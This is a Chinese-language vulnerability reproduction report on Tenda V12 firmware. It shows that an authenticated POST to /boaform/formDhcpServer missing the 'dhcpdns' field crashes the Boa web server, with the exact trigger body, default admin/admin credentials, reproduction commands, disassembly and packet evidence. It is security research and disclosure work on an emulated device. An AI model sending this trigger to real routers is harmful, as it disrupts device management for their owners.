# VULN-v12-sweep1-formdhcpd-dhcpdns —— Tenda V12 V56.1.1.11 `/boaform/formDhcpServer` 缺 `dhcpdns` 参数时写只读默认串导致 Boa 崩溃（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Tenda V12，固件 V56.1.1.11（MIPS32 大端 / uClibc 0.9.33；镜像 digest
  `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`）
- 发现来源：用户第三轮要求「深入挖掘超危与高危」，本轮做切片 1（60 个 boa handler）的
  请求参数 → 无界拷贝/格式化穷尽扫时动态发现；非单 CVE 种子流程，未做 NVD 扩展。
- 漏洞组件：厂商 `boa`（Boa/0.93.15，`/bin/boa`，**未改动**）的 handler `formDhcpd`
  （`0x473300`，`boaFormDefine` 注册名 `formDhcpServer`，注册调用点 `0x425954`，
  URL `/boaform/formDhcpServer`）
- 触发：管理员登录（默认 `admin`/`admin`）后，向 `/boaform/formDhcpServer` 发
  `application/x-www-form-urlencoded` POST，字段
  `dhcpdenable=2&dhcpSubnetMask=255.255.255.0&submit-url=/dhcp.asp`，
  **不带 `dhcpdns` 字段**
- 根因一句话：`dhcpdns` 缺失时 `boaGetVar(req,"dhcpdns","")` 返回第 3 参数（`.rodata` 里的
  空串字面量 `0x4e0ba8`，位于 Boa 的只读 PT_LOAD 映射），handler 随后对返回值做就地改写
  （`sb` @`0x473e54`）→ 写只读页 → `SIGSEGV` → Boa 的 `sigsegv` 处理器（`0x41da1c`，
  syslog → dump_request → unlink `/var/run/boa.pid` → `abort()`）→ **Boa 进程死亡**
- 可观察现象（对照 → 触发）：
  - 对照：同一 POST 加上 `dhcpdns=1` → `HTTP 200`（错误页 “Invalid DNS address!”），
    随后 `GET /admin/login.asp` → 200，Boa 存活
  - 触发：不带 `dhcpdns` → POST 只收到 `ACK` 和 `FIN, ACK`，**无任何 HTTP 响应**；
    随后 `GET /admin/login.asp` 收到 `RST, ACK`（pcap 帧 63/65），存活探测连接失败
- 证据（本目录）：
  - `evidence/VULN-v12-sweep1-formdhcpd-dhcpdns.pcap` —— 65 帧真实抓包（21,120 字节，
    sha256 见 `evidence/SHA256SUMS`）
  - `poc/vuln-v12-sweep1-formdhcpd-dhcpdns.py` —— 可独立运行的 PoC，末行
    `REPRO_VERDICT: PASS ...`
  - 本报告 —— 含静态反汇编、qemu 执行轨迹定位、pcap 逐帧摘要

## 2. 前置条件与边界

- 需要：能访问设备管理口 TCP 80（Boa 的 `/boaform/` 接口）。
- 需要管理员会话：`boa.conf` 配了 `Auth /boaform/admin /var/boaUser.passwd`，未登录的
  `POST /boaform/formDhcpServer` 被 Boa 网关 302 到 `/admin/login.asp`，handler 不执行。
  登录 `POST /boaform/admin/formLogin`（`save=Login&username=admin&password=admin`）→
  `301 /easySet.html`；Boa 按**源 IP** 记住授权，不设 cookie。默认凭据来自
  `/etc/config_default.xml` 的 `SUSER_NAME=admin`、`SUSER_PASSWORD=admin`（本镜像 entry 把它们
  写进 MIB）。
  - 另有一条独立的既有复现可绕开登录（`VULN-v12-misc-authbypass`：`auth_authorize` 前缀边界
    缺陷，未授权可达任意 handler）。本报告只按「管理员会话」路径复现，不依赖那条缺陷。
- 需要 `dhcpdenable=2`：`formDhcpd` 开头 `boaGetVar("dhcpdenable")` → `sscanf("%u")` →
  `mib_set(0x48, 值)` → `mib_get(0x48)` 必须等于 2 才进入后面分支
  （`0x4734dc bne $v0,2 -> 0x474268`）。
- 需要 `dhcpSubnetMask` 是合法 IPv4（`inet_aton` @`0x4738a8` 成功，否则
  `0x4738ac bnez` 之后走错误页并在读 `dhcpdns` 之前返回）。
- `dhcpRangeStart` / `dhcpRangeEnd` / `ltime` / `dname` / `ip` 可以不传（各自
  `boaGetVar` 后 `lb; beqz` 跳过对应解析块），`dhcpdns` 字段**不能出现**（见 §5.2）。
- 未覆盖 / 未验证（如实边界）：
  - 只证明到「请求触发的 Boa 进程崩溃（DoS）」。这不是内存破坏型漏洞：写目标固定为
    `boaGetVar` 的默认串常量（`.rodata`），字节值只有首字节 `-0x30` 的换算，**不可控**
    （不是任意写、不是栈/堆溢出），**不声称 RCE**。
  - 该 handler 是管理员登录后才可达的（`/boaform/` 有 `Auth` 保护），无鉴权面的可达性依赖
    上面提到的既有 `VULN-v12-misc-authbypass`，本报告未组合验证。
  - 未在物理设备上验证；未验证 WAN 侧可达性；未验证其它固件版本/型号。
  - 顺带观察（未深入）：`dhcpdns` 字段**存在但值为空**（`dhcpdns=`）或 `dhcpdns=0` 时，
    `boaGetVar` 返回的是可写临时缓冲，不崩溃，逻辑继续走到 `0x4743d0` 之后的路径
    （snprintf/read_pid/kill/restart_lanip），实测该请求 8 秒无响应且 Boa 进程停在
    `nanosleep`（>50 秒不恢复），属另一种行为，本报告不作结论。

## 3. 复现环境

- 镜像：`docker image inspect --format '{{.Id}}'` →
  `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`
  （镜像名按脱敏约定不写前缀，用 `docker images --format '{{.Repository}}:{{.Tag}}' |
  grep ':56.1.1.11$'` 自发现）。
- 启动：`docker run -itdP --name <name> <image>`（`-P` 每次分配不同宿主端口，
  `docker port <name> 80/tcp` 现查；容器无提权参数）。就绪约 1–2 秒。
- 与真实设备的差异（仿真垫片，厂商 `boa` 原样未改，详见仓库 README）：
  1. 厂商 MIPS32 二进制经 `qemu-mips-static` + `chroot /v12root` 运行。
  2. `/bin/configd` 打了 `mib_init()` 强制成功的补丁，MIB 只有 entry 播种的
     `SUSER_NAME`/`SUSER_PASSWORD` 等少数项。
  3. **崩溃后 Boa 不会被 entry.sh 的 supervisor 拉起**：判活是
     `/busybox ps | /busybox grep -q 'qemu-mips-static /bin/boa'`，`ps` 输出包含 `grep`
     自身命令行（含该串），恒为真。触发崩溃后容器里 Boa 一直死着，**复跑（包括
     `repro-verify.sh` 再跑一遍 PoC）前必须 `docker restart`**。
  4. `docker restart` 之后 `-P` 的宿主端口**可能变化**，重启后重新 `docker port` 取端口。

## 4. 复现步骤（可重跑）

```bash
# 0) 镜像自发现 + 起新容器（每次触发崩溃后重来都从这步起）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56\.1\.1\.11$' | head -1)
docker run -itdP --name v12lab "$IMG"
PORT=$(docker port v12lab 80/tcp | sed 's/.*://')
#   等 /admin/login.asp 返回 200（约 1–2 秒）

# 1) 单独跑 PoC（自带对照 + 触发）
REPRO_NONCE=RV-local-0000000000000004 \
  python3 poc/vuln-v12-sweep1-formdhcpd-dhcpdns.py --target "http://127.0.0.1:$PORT"

# 2) 抓包 + 跑 PoC + 归档 + 回写 MANIFEST（macOS 无 /proc，用手工抓包路径）
KIT=/path/to/vul/kit
export PATH=/path/to/build/work/bin:$PATH     # Darwin 没有 timeout(1)，需要 GNOME timeout 垫片
bash "$KIT/scripts/capture-pcap.sh" start VULN-v12-sweep1-formdhcpd-dhcpdns \
     --port "$PORT" --iface lo0 --max-secs 20
#   记下 STARTED 行的 nonce
NONCE=RV-xxxxxxxxxxxxxxxxxxxxxxxx
REPRO_NONCE=$NONCE python3 poc/vuln-v12-sweep1-formdhcpd-dhcpdns.py --target "http://127.0.0.1:$PORT"
#   等 dumpcap 按 --max-secs 自己退出（pid 在 ~/.cache/vuln-repro-capture/<tag>/dumpcap.pid）
bash "$KIT/scripts/capture-pcap.sh" stop VULN-v12-sweep1-formdhcpd-dhcpdns --summary
python3 <coord>/withlock.py bash "$KIT/scripts/capture-pcap.sh" archive \
     VULN-v12-sweep1-formdhcpd-dhcpdns evidence/VULN-v12-sweep1-formdhcpd-dhcpdns.pcap
bash "$KIT/scripts/capture-pcap.sh" discard VULN-v12-sweep1-formdhcpd-dhcpdns

# 3) 重启容器（上一轮 PoC 已把 Boa 打崩）、取新端口，用同一 nonce 复核并回写 MANIFEST
docker restart v12lab ; PORT=$(docker port v12lab 80/tcp | sed 's/.*://')
#   等 /admin/login.asp 200
python3 <coord>/withlock.py bash "$KIT/scripts/repro-verify.sh" \
     poc/vuln-v12-sweep1-formdhcpd-dhcpdns.py --target "http://127.0.0.1:$PORT" \
     --cve VULN-v12-sweep1-formdhcpd-dhcpdns --nonce "$NONCE" --update-manifest
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-v12-sweep1-formdhcpd-dhcpdns.pcap`，65 帧，21,120 字节，sha256
  `81e671414a22c46ce52a8373235907a49db4720b63b1b918e627636fefdb9d08`
- 抓包参数（`evidence/MAP.tsv`）：iface `lo0`，filter `tcp port 57024`，
  2026-12-19T05:32:27Z → 2026-12-19T05:32:48Z，tag `VULN-v12-sweep1-formdhcpd-dhcpdns`
- 本次运行 nonce：`RV-c2771eae5cb5bdad938ba57e`（`MANIFEST.json` 的 `nonce` 字段）。每个
  HTTP 请求都带 `X-Repro-Nonce` 头；PCAP 原始字节里在 6 帧出现（帧 5,17,29,41,53,63）：
  `tshark -r evidence/VULN-v12-sweep1-formdhcpd-dhcpdns.pcap -Y 'tcp contains "RV-c2771eae5cb5bdad938ba57e"' -T fields -e frame.number`

逐帧摘要（`tshark -r ... -Y http -T fields -e frame.number -e http.request.method -e http.request.uri -e http.response.code`）：

| 帧 | 请求 | 响应帧 | 响应 | 说明 |
|---|---|---|---|---|
| 5 | `GET /admin/login.asp` | 9 | `200` | 基线：Boa 在线 |
| 17 | `POST /boaform/admin/formLogin` | 21 | `301 → /easySet.html` | 登录 admin/admin |
| 29 | `POST /boaform/formDhcpServer`（CL 75，`dhcpdenable=2&dhcpSubnetMask=255.255.255.0&dhcpdns=1&submit-url=%2Fdhcp.asp`） | 33 | `200` | 对照：`dhcpdns` 存在 → 返回错误页 `Invalid DNS address!`，正常处理 |
| 41 | `GET /admin/login.asp` | 45 | `200` | 对照：Boa 存活 |
| 53 | `POST /boaform/formDhcpServer`（CL 65，`dhcpdenable=2&dhcpSubnetMask=255.255.255.0&submit-url=%2Fdhcp.asp`） | 54/55 | `ACK` → `FIN, ACK`，**无 HTTP 响应** | 触发：缺 `dhcpdns` → 写只读页 SIGSEGV，进程死，连接被内核关闭 |
| 63 | `GET /admin/login.asp` | 64/65 | `ACK` → **`RST, ACK`** | 触发后 Boa 已死，存活探测被重置（无 HTTP 响应） |

### 5.2 静态（厂商 `boa` 未改，反汇编）

`formDhcpd` @ `0x473300`（`work/rootfs/bin/boa`，MIPS32 大端；符号名来自
`work/boa_syms.txt`）：

```
0x473300  lui/addiu/addu $gp                ; frame
0x47330c  addiu $sp, $sp, -0x168            ; frame = 0x168
...
; dhcpdenable 解析 + 落 MIB 0x48，==2 才继续
0x4734dc  bne   $v0, 2 -> 0x474268
...
; dhcpSubnetMask（不传/传错会提前返回）
0x473864  boaGetVar(req, "dhcpSubnetMask", "")   ; a2 = 0x4e0ba8（空串默认）
0x473894  inet_aton(...)
0x4738ac  bnez  $v0 -> 0x4738f8                   ; 成功才继续
...
; dhcpdns：缺省时 boaGetVar 返回 a2 = 0x4e0ba8（.rodata 空串）
0x473e14  a1 = 0x4e0f8c 'dhcpdns'
0x473e20  jalr  boaGetVar
0x473e34  sw    $v0, 0x4c($fp)
0x473e38  lw    $t8, 0x4c($fp)
0x473e3c  lb    $t8, ($t8)        ; 读首字节
0x473e44  addiu $t8, $t8, -0x30   ; ASCII 数字 -> 数
0x473e50  lw    $t8, 0x4c($fp)
0x473e54  sb    $v0, ($t8)        ; ← 就地写回：缺省时目标 = 0x4e0ba8（只读页）
0x473eb4  lw    $t8, 0x4c($fp)
0x473eb8  lb    $v0, ($t8)
0x473ec0  bne   $v0, 1 -> 0x474260
```

`boaGetVar` @ `0x422d14` 的缺省返回值路径：

```
0x422fbc  lw   $t8, 0x24($fp)    ; getcgiparam_multipart 的返回值
0x422fc0  bgez $t8, 0x422fd4     ; 找到参数 -> 分配临时缓冲（addTempStr）
0x422fc8  lw   $t8, 0xe0($fp)    ; 找不到    -> 返回 a2（第 3 参数）
0x422fcc  b    0x423054
0x423054  move $v0, $t8
...
0x42303c  jalr addTempStr        ; 有值时的返回缓冲（malloc，可写）
```

- `formDhcpd` 里所有 `boaGetVar` 调用的第 3 参数都是 `0x4e0ba8`（`$t8=0x4e0000` + `0xba8`），
  文件偏移处内容为 `\0`（空串字面量），与 `dhcpdenable`/`dhcpSubnetMask` 等参数字符串同处
  `0x4e0xxx` 段 —— 属于 Boa 第一个 PT_LOAD 的只读区：运行时 `/proc/<pid>/maps` 该段为
  `r--p`（`00408000-00514000 r--p … /v12root/bin/boa`，host 地址；guest 地址为
  `0x400000-0x50c000`）。
- 因此**缺 `dhcpdns` 时**：`0x473e3c` 读只读页没问题，`0x473e54` 的 `sb` 写到只读页 →
  `SIGSEGV`。**传了 `dhcpdns` 时**：`boaGetVar` 返回 `addTempStr` 的可写缓冲，`sb` 无害，
  继续走 `lb == 1` 分支（`dhcpdns=1` → 读 `dns1`，`inet_aton` 失败 → 错误页返回）。
- 这也解释了「为什么只有缺字段才崩」：`dhcpdns` 存在但为空串（`dhcpdns=`）时，
  `getcgiparam_multipart` 返回 0 长度参数，`boaGetVar` 走 `bgez` 的可写临时缓冲分支，
  `sb` 不触发异常（实测该请求不崩、随后 8s 无响应且进程睡了，见 §2 边界）。

### 5.3 qemu 执行轨迹（调试证据，非交付件）

为定位崩溃点，在容器内用 `qemu-mips-static -d exec,nochain -D /var/log/qlog3 /bin/boa`
跑同一 PoC 的触发请求（guest 地址坐标 = ELF vaddr，`-d exec` 每次 TB 入口打印
`[00000000/<pc>/...]`）：

- 触发请求执行到 handler 的 TB `00473e30`（`boaGetVar("dhcpdns")` 的返回点，见 5.2），
  该 TB 包含 `lb`/`sb` 直到 `0x473e6c jalr`；
- 轨迹的下一条 TB 直接是 `0041da1c` —— 即 Boa 的 `sigsegv` 处理器
  （`work/boa_syms.txt`：`0041da1c sigsegv`）。该函数体：
  `syslog(6,…)` → `dump_request(*(crashdebug_current))` → `fclose(...)` →
  `unlink("/var/run/boa.pid")` → `abort()`（`0x41dae4 jalr abort`）——随后的轨迹正是
  `syslog/vsyslog/strftime/…` 的时间戳格式化调用链；
- 没有看到 `0x473e74`（`mib_get` 之后的返回点）之后的任何 handler 代码 —— 进程是被
  `sigsegv` 处理器 `abort()` 掉的；
- `docker top` 对照：崩溃前有 `/qemu-mips-static /bin/boa` 的 PID，触发后该 PID 消失
  （仅剩 `entry.sh`、`configd`）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | `GET /admin/login.asp` | 200 | 200（帧 5/9） |
| 登录 | `POST /boaform/admin/formLogin`（admin/admin） | 301 | 301 → `/easySet.html`（帧 17/21） |
| 对照 | `dhcpdenable=2&dhcpSubnetMask=255.255.255.0&dhcpdns=1&submit-url=/dhcp.asp` | 200，存活 | 200 “Invalid DNS address!”；`GET /admin/login.asp` 200（帧 29-45） |
| 触发 | 同前，去掉 `dhcpdns` | 崩溃 | POST 无 HTTP 响应（FIN），后续探测被 RST（帧 53-65），Boa 进程消失 |

判定：`poc/vuln-v12-sweep1-formdhcpd-dhcpdns.py` 的 4 条 `[PASS]` 全部成立，退出码 0；
`repro-verify.sh` 复核 PCAP 含本次 nonce、sha/帧数与 `SHA256SUMS` 一致 → `REPRO_VERIFY: PASS`。

## 7. 没测 / 未成功的部分（如实边界）

- **只证明到「Boa 崩溃（DoS）」**。写目标是固定只读常量地址（`.rodata` 空串），写入值
  也只是首字节 `-0x30` 的结果；**不是可控写、不是栈/堆溢出**，不做任何 RCE / 提权声明。
- 崩溃只在管理员会话下验证（`/boaform/` 由 Boa `Auth` 保护）；未授权可达性只能依赖既有
  `VULN-v12-misc-authbypass`（本报告未组合验证）。
- `dhcpdns=`（空值）/ `dhcpdns=0` 的后续路径（`0x4743d0` 之后 → `read_pid`/`kill`/
  `restart_lanip`，实测 8s 无响应、进程停在 `nanosleep`）只观察到现象，未作根因分析。
- 未在物理设备上验证；未验证 WAN 侧可达性；未验证其它固件版本/型号。
- 本轮切片 1 其它 handler 的扫描结论见
  `/Users/xuan/SEC/chat/tenda_v12_56.1.1.11_build/coordination/coverage-v12cmdi1.md`。

## 8. 参考

- 无公开公告（本轮为自研挖掘，非种子 CVE 流程）；厂商 `boa`（Boa/0.93.15）未改动，
  上述地址与指令均来自 `work/rootfs/bin/boa` 的静态反汇编（`work/boa_syms.txt` 符号表）。
- 同切片的既有交付件（同为 Boa 崩溃型 DoS 的栈溢出类）：
  `REPORT-VULN-v12-cmdi1-formdhcpv6.md`、`REPORT-VULN-v12-cmdi1-formdhcpv6-domainstr.md`、
  `REPORT-VULN-v12-cmdi1-formdomainblk.md`、`REPORT-VULN-v12-cmdi1-formipv6route.md`、
  `REPORT-VULN-v12-cmdi1-formipv6route-nexthop.md`。
